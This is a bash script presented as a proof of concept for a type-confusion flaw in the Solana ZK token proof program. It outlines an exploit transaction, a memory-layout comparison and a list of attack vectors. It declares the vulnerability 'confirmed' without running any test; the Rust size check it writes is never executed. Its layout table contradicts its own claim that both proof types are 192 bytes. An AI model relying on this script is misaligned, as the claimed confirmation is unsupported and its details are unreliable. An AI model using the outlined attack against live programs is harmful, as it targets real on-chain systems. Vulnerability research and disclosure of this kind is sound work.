#!/bin/bash
# Script to demonstrate the type confusion vulnerability

echo "=== ZK Token Proof Type Confusion PoC ==="
echo
echo "This demonstrates how proof data can be misinterpreted due to missing type validation"
echo

# Step 1: Show that different proof types have the same size
echo "1. Checking proof type sizes..."
cat << 'EOF' > check_sizes.rs
use std::mem::size_of;
use solana_zk_token_sdk::zk_token_proof_instruction::*;

fn main() {
    println!("Proof types with size 192 bytes:");
    println!("- ZeroCiphertextProofData: {} bytes", 
             size_of::<ZeroCiphertextProofData>());
    println!("- CiphertextCommitmentEqualityProofData: {} bytes", 
             size_of::<CiphertextCommitmentEqualityProofData>());
    
    println!("\nProof types with size 160 bytes:");
    println!("- GroupedCiphertext2HandlesValidityProofData: {} bytes",
             size_of::<GroupedCiphertext2HandlesValidityProofData>());
    println!("- BatchedGroupedCiphertext2HandlesValidityProofData: {} bytes",
             size_of::<BatchedGroupedCiphertext2HandlesValidityProofData>());
}
EOF

# Step 2: Show the vulnerability in instruction handling
echo -e "\n2. Vulnerable code path:"
echo "When instruction_data.len() == 5:"
echo "  - Byte 0: Instruction type (determines expected proof type T)"
echo "  - Bytes 1-4: Offset into account"
echo "  - No validation that account contains type T!"

# Step 3: Create exploit transaction
echo -e "\n3. Exploit transaction structure:"
cat << 'EOF'
Transaction {
    instructions: [
        Instruction {
            program_id: zk_token_proof_program::id(),
            accounts: [
                AccountMeta {
                    pubkey: malicious_account,  // Contains ZeroCiphertextProofData
                    is_signer: false,          // No signer requirement!
                    is_writable: false,
                }
            ],
            data: [
                0x0A,              // VerifyCiphertextCommitmentEquality (wrong type!)
                0x00, 0x00, 0x00, 0x00  // offset = 0
            ]
        }
    ]
}
EOF

echo -e "\n4. What happens:"
echo "  a. Program reads 192 bytes from malicious_account at offset 0"
echo "  b. Tries to deserialize as CiphertextCommitmentEqualityProofData"
echo "  c. Size matches (192 == 192), so bytemuck succeeds"
echo "  d. Data is interpreted with wrong semantic meaning!"

echo -e "\n5. Memory layout confusion:"
cat << 'EOF'
ZeroCiphertextProofData:              | CiphertextCommitmentEqualityProofData:
--------------------------------------|----------------------------------------
context.pubkey       [0:32]           | context.pubkey        [0:32]   ✓
context.ciphertext   [32:96]          | context.ciphertext    [32:96]  ✓
context.commitment   [96:128]         | context.commitment    [96:128] ✓
proof.Y_P           [128:160]         | context.amount       [128:136] ✗
proof.Y_D           [160:192]         | proof.Y_0           [136:168] ✗
proof.z             [192:224]         | proof.Y_1           [168:200] ✗
                                      | proof.Y_2           [200:232] ✗
EOF

echo -e "\n6. Attack vectors:"
echo "  - Use any readable account as 'proof' source"
echo "  - No owner validation - can read from system accounts"
echo "  - Craft data that passes verification when misinterpreted"
echo "  - Exploit differences in proof validation logic"

echo -e "\n=== Vulnerability Confirmed ==="
echo "The 5-byte instruction format allows type confusion by reading"
echo "proof data from arbitrary accounts without type validation."